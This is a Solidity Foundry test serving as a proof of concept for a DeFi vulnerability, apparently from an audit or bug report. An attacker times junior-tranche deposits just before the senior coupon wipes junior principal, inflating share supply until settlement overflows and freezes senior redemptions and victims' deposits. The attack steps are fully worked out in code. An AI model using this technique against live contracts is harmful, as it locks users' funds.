// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

// PoC: junior deposit activation is deferred only at exactly zero junior principal. While the senior
// coupon drains junior principal, an unprivileged depositor can time permissionless settlements to the last second
// before the wipe (1..c atoms left), so each activation multiplies junior share supply by about d / p. After enough
// rounds the next deposit quote overflows inside HousePool.settleLpEpoch and every LP epoch settlement reverts,
// including funding of matured senior redemptions.

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";
import {SafeCast} from "@openzeppelin/contracts/utils/math/SafeCast.sol";
import {TrancheVault} from "@plether/perps/TrancheVault.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {console2} from "forge-std/console2.sol";

contract PocTest is BasePerpTest {

    address internal seniorLp = address(0xA11CE);
    address internal attacker = address(0xBAD);
    address internal victim = address(0xB0B);

    uint256 internal constant SENIOR_ASSETS = 1_000_000e6;
    uint256 internal constant VICTIM_DEPOSIT = 1000e6;
    uint256 internal constant FREEZE_TARGET = 2 days; // chosen by the attacker; cost is the coupon over this window
    uint256 internal constant POISON_CAP = 50_000e6; // attacker capital parked in the poison epoch (refunded later)
    uint256 internal constant SENIOR_REDEEM_SHARES_DIVISOR = 10; // senior LP redeems 10% of its shares
    uint256 internal constant BPS_YEAR = 10_000 * 31_536_000;
    uint256 internal constant MAX_ROUNDS = 40;

    struct Poisoned {
        uint256 maturity;
        uint256 depositEpoch;
        uint256 victimRequestId;
        uint256 seniorRedeemRequestId;
        uint256 seniorRedeemShares;
        uint256 rounds;
        uint256 attackerSpent;
        uint256 attackerPoisonDeposit;
    }

    function _initialJuniorDeposit() internal pure override returns (uint256) {
        return 0;
    }

    function _initialJuniorSeedDeposit() internal pure override returns (uint256) {
        return 200e6;
    }

    function setUp() public override {
        super.setUp();
        _fundSenior(seniorLp, SENIOR_ASSETS);
    }

    // ------------------------------------------------------------------
    // helpers
    // ------------------------------------------------------------------

    /// @dev Stand-in for the keeper/Pyth mark refresh that BasePerpTest._fundTrancheAsync also uses.
    function _refreshMark() internal {
        uint256 markPrice = engine.lastMarkPrice();
        vm.prank(address(router));
        engine.updateMarkPrice(markPrice == 0 ? 1e8 : markPrice, SafeCast.toUint64(block.timestamp));
    }

    function _couponPerSecond() internal view returns (uint256) {
        return pool.seniorPrincipal() * pool.seniorRateBps() / BPS_YEAR;
    }

    /// @dev Junior principal the next reconcile would leave at `t` (coupon only; no positions, no revenue).
    function _juniorAt(
        uint256 t
    ) internal view returns (uint256) {
        uint256 j = pool.juniorPrincipal();
        uint256 ck = pool.lastSeniorCouponCheckpointTime();
        if (t <= ck) {
            return j;
        }
        uint256 coupon = pool.seniorPrincipal() * pool.seniorRateBps() * (t - ck) / BPS_YEAR;
        return coupon >= j ? 0 : j - coupon;
    }

    /// @dev Last second before the coupon takes the stored junior principal to zero, and the principal left then.
    function _nearWipeTime() internal view returns (uint256 t, uint256 p) {
        uint256 j = pool.juniorPrincipal();
        uint256 sr = pool.seniorPrincipal() * pool.seniorRateBps();
        uint256 dt = (j * BPS_YEAR - 1) / sr;
        t = pool.lastSeniorCouponCheckpointTime() + dt;
        p = j - (sr * dt) / BPS_YEAR;
    }

    function _quoteOverflows(
        uint256 assets,
        uint256 pricingAssets,
        uint256 supply
    ) internal view returns (bool) {
        try juniorVault.quoteDepositFromState(assets, pricingAssets, supply, 0) returns (uint256 q) {
            return q > type(uint256).max - supply;
        } catch {
            return true;
        }
    }

    function _requestJuniorDeposit(
        address lp,
        uint256 assets
    ) internal returns (uint256 requestId) {
        settlementToken.mint(lp, assets);
        vm.startPrank(lp);
        settlementToken.approve(address(juniorVault), assets);
        requestId = juniorVault.requestDeposit(assets, lp, lp);
        vm.stopPrank();
    }

    function _trySettle() internal returns (bool ok, bytes memory ret) {
        (ok, ret) = address(pool).call(abi.encodeWithSelector(pool.settleLpEpoch.selector, uint256(0), uint256(0)));
    }

    /// @dev Drives the public lifecycle until the next junior deposit epoch can no longer be activated.
    function _driveToPoison() internal returns (Poisoned memory r) {
        // Precondition: junior is being drained by the senior coupon (no positions, no revenue). Wait, as any
        // observer can, until the epoch before the one in which the coupon would wipe junior.
        (uint256 firstT,) = _nearWipeTime();
        uint256 requestAt = (firstT / 1 hours - 1) * 1 hours + 60;
        uint256 poisonDeposit;
        assertGt(requestAt, block.timestamp, "seed must not drain before the attack window");
        vm.warp(requestAt);
        _refreshMark();

        for (uint256 round = 1; round <= MAX_ROUNDS; ++round) {
            (uint256 t, uint256 p) = _nearWipeTime();
            (uint256 reqEpoch,) = juniorVault.getRequestEpochWindow();
            uint256 maturity = juniorVault.depositEpochStart(reqEpoch);
            assertGe(t, maturity, "junior must still be positive when the epoch matures");
            uint256 supply = juniorVault.accruedTotalSupply();

            // Poison when a deposit epoch maturing now could not be activated at any second before the wipe.
            if (poisonDeposit != 0) {
                assertTrue(
                    _quoteOverflows(poisonDeposit, _juniorAt(maturity), supply), "attacker deposit alone overflows"
                );
                _requestJuniorDeposit(attacker, poisonDeposit);
                r.attackerPoisonDeposit = poisonDeposit; // refundable once the coupon wipes junior
                r.victimRequestId = _requestJuniorDeposit(victim, VICTIM_DEPOSIT);
                r.depositEpoch = reqEpoch;
                assertEq(r.victimRequestId, reqEpoch, "victim and attacker share the poisoned epoch");

                r.seniorRedeemShares = seniorVault.balanceOf(seniorLp) / SENIOR_REDEEM_SHARES_DIVISOR;
                vm.prank(seniorLp);
                r.seniorRedeemRequestId = seniorVault.requestRedeem(r.seniorRedeemShares, seniorLp, seniorLp);
                assertEq(r.seniorRedeemRequestId, reqEpoch, "senior redemption matures in the poisoned epoch");

                r.maturity = maturity;
                r.rounds = round - 1;
                vm.warp(maturity);
                _refreshMark();
                console2.log("poison epoch", reqEpoch);
                console2.log("junior supply at poison", supply);
                console2.log("junior principal at maturity", _juniorAt(maturity));
                console2.log("attacker rounds", r.rounds);
                console2.log("attacker assets spent (atoms)", r.attackerSpent);
                console2.log("attacker refundable poison deposit (atoms)", r.attackerPoisonDeposit);
                return r;
            }

            // Size the next attacker deposit so junior survives until 60 s after the following epoch matures.
            uint256 nextMaturity = (t % 1 hours) < (1 hours - 5 minutes) ? (t / 1 hours + 1) * 1 hours
                                                                         : (t / 1 hours + 2) * 1 hours;
            uint256 d = _couponPerSecond() * (nextMaturity + 60 - t);
            if (d < pool.minTrancheDepositAssets()) {
                d = pool.minTrancheDepositAssets();
            }
            // Final round: a larger activation D sets the freeze length (D / coupon rate). The poison epoch then needs
            // assets A of about 2^256 * p / supplyBefore, independent of D.
            {
                uint256 dFinal = d + _couponPerSecond() * FREEZE_TARGET;
                if (!_quoteOverflows(dFinal, p, supply)) {
                    uint256 supplyAfter = supply + juniorVault.quoteDepositFromState(dFinal, p, supply, 0);
                    uint256 juniorAtNextMaturity = p + dFinal - _couponPerSecond() * (nextMaturity - t + 1);
                    uint256 aReq = Math.mulDiv(
                        type(uint256).max - supplyAfter, juniorAtNextMaturity + 1, supplyAfter + 1000, Math.Rounding.Ceil
                    );
                    uint256 aFinal = aReq + aReq / 10 + 1;
                    if (aFinal <= POISON_CAP && _quoteOverflows(aFinal, juniorAtNextMaturity, supplyAfter)) {
                        d = dFinal;
                        poisonDeposit = aFinal;
                    }
                }
            }
            assertFalse(_quoteOverflows(d, p, supply), "intermediate round must activate");
            _requestJuniorDeposit(attacker, d);
            r.attackerSpent += d;

            // Permissionless no-position settlement at the chosen second.
            vm.warp(t);
            _refreshMark();
            (, uint256 pendingJunior) = pool.getPendingDepositTrancheState();
            assertEq(pendingJunior, p, "junior pricing assets at settlement");
            IHousePool.LpEpochSettlementResult memory res = _settleLpEpochForTest();
            assertEq(res.juniorDepositAssets, d, "attacker deposit activated");

            console2.log("round", round);
            console2.log("  pricing junior principal p", p);
            console2.log("  deposit d", d);
            console2.log("  junior supply after", juniorVault.totalSupply());
        }
        revert("did not reach poison");
    }

    // ------------------------------------------------------------------
    // tests
    // ------------------------------------------------------------------

    function test_junior_deposit_quote_overflow_halts_lp_settlement_PoC_NearWipeDepositsOverflowFreezesLpSettlement() public {
        Poisoned memory r = _driveToPoison();
        bytes memory panic11 = abi.encodeWithSignature("Panic(uint256)", uint256(0x11));

        (uint256 tZero,) = _nearWipeTime();
        tZero += 1; // first second at which the coupon has taken junior to exactly zero
        console2.log("freeze length while junior > 0 (s)", tZero - r.maturity);

        uint256[4] memory probes = [r.maturity, r.maturity + 1 hours, (r.maturity + tZero) / 2, tZero - 1];
        for (uint256 i; i < probes.length; ++i) {
            vm.warp(probes[i]);
            _refreshMark();
            assertGt(_juniorAt(probes[i]), 0, "junior still positive");
            (bool ok, bytes memory ret) = _trySettle();
            assertFalse(ok, "every LP epoch settlement reverts");
            assertEq(ret, panic11, "arithmetic overflow panic 0x11");
            console2.log("settleLpEpoch reverted at t =", probes[i]);
            console2.logBytes(ret);

            assertEq(
                seniorVault.claimableRedeemRequest(r.seniorRedeemRequestId, seniorLp),
                0,
                "matured senior redemption stays unfunded"
            );
            assertEq(
                seniorVault.pendingRedeemRequest(r.seniorRedeemRequestId, seniorLp),
                r.seniorRedeemShares,
                "senior shares stay escrowed"
            );

            vm.prank(victim);
            vm.expectRevert(TrancheVault.TrancheVault__DepositEpochAlreadyActive.selector);
            juniorVault.cancelPendingDeposit(r.victimRequestId);
        }
    }

    function test_junior_deposit_quote_overflow_halts_lp_settlement_PoC_OwnerPauseRestoresRedemptionFundingOnly() public {
        Poisoned memory r = _driveToPoison();
        bytes memory panic11 = abi.encodeWithSignature("Panic(uint256)", uint256(0x11));

        (bool ok, bytes memory ret) = _trySettle();
        assertFalse(ok, "frozen before pause");
        assertEq(ret, panic11);

        pool.pause(); // owner / pauser only
        IHousePool.LpEpochSettlementResult memory res = pool.settleLpEpoch(0, 0);
        assertGt(res.seniorFundedAssets, 0, "pause lets senior redemption funding through");
        assertTrue(res.entriesDeferred, "deposit activation skipped while paused");
        assertGt(
            seniorVault.claimableRedeemRequest(r.seniorRedeemRequestId, seniorLp), 0, "senior redemption now claimable"
        );

        // Pause does not unlock the victim's matured junior deposit.
        vm.prank(victim);
        vm.expectRevert(TrancheVault.TrancheVault__DepositEpochAlreadyActive.selector);
        juniorVault.cancelPendingDeposit(r.victimRequestId);

        // Unpausing while junior is still positive brings the freeze back.
        vm.warp(block.timestamp + 1 hours);
        _refreshMark();
        assertGt(_juniorAt(block.timestamp), 0, "junior still positive");
        pool.unpause();
        (ok, ret) = _trySettle();
        assertFalse(ok, "freeze resumes after unpause");
        assertEq(ret, panic11);
    }

    function test_junior_deposit_quote_overflow_halts_lp_settlement_PoC_FreezeEndsOnlyWhenCouponWipesJunior() public {
        Poisoned memory r = _driveToPoison();
        (uint256 tLast,) = _nearWipeTime();
        vm.warp(tLast + 1);
        _refreshMark();
        assertEq(_juniorAt(block.timestamp), 0, "coupon has taken junior to zero");

        IHousePool.LpEpochSettlementResult memory res = pool.settleLpEpoch(0, 0);
        assertGt(res.seniorFundedAssets, 0, "senior redemption funded once junior is wiped");
        assertEq(res.juniorDepositAssets, 0, "junior activation deferred at zero principal");
        assertTrue(res.entriesDeferred);

        uint256 before = settlementToken.balanceOf(victim);
        vm.prank(victim);
        juniorVault.cancelPendingDeposit(r.victimRequestId);
        assertEq(settlementToken.balanceOf(victim) - before, VICTIM_DEPOSIT, "victim refunded only after the wipe");
        console2.log("freeze ended at t =", block.timestamp);
        console2.log("freeze length (s)", block.timestamp - r.maturity);
    }

}
